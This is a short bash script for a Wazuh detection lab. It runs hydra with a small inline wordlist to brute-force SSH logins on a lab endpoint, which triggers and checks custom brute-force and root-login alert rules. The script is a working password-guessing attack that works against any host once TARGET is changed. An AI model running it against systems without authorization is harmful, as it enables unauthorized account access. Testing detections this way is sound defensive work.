#!/usr/bin/env bash
# brute-force-ssh.sh - Generate an SSH brute-force against a monitored endpoint.
# LAB-ONLY. Point TARGET at your own Wazuh-monitored endpoint.
# Requires: hydra (installed on the attacker endpoint, e.g. endpoint-2).
#
# Usage (from the attacker endpoint):
#   TARGET=endpoint-1 USER=root ./brute-force-ssh.sh
#
# What it proves in Wazuh:
#   - N failed SSH auths  -> stock 5760 -> custom 100001 (brute-force, lvl 10)
#   - a successful root   -> custom 100004 (direct root login, lvl 8)
#   - a successful non-root (socuser) win after the burst
#                          -> custom 100002 (successful login, lvl 12)

set -uo pipefail

TARGET="${TARGET:-endpoint-1}"
USER="${USER:-root}"

# Small lab wordlist (do NOT use a real leak list for a lab).
WORDLIST="$(mktemp)"
printf 'password\n123456\nadmin\nletmein\nqwerty\nwelcome\ntest\nrootme\nchangeme\nsecret\nS0cus3rPw!\n' > "$WORDLIST"

echo "[*] Launching hydra SSH brute-force against ${TARGET} (user: ${USER})"
hydra -l "$USER" -P "$WORDLIST" ssh://"$TARGET" -t 4 -v

rm -f "$WORDLIST"
echo "[+] Done. Check the Wazuh dashboard for rules 100001 / 100002 / 100004."
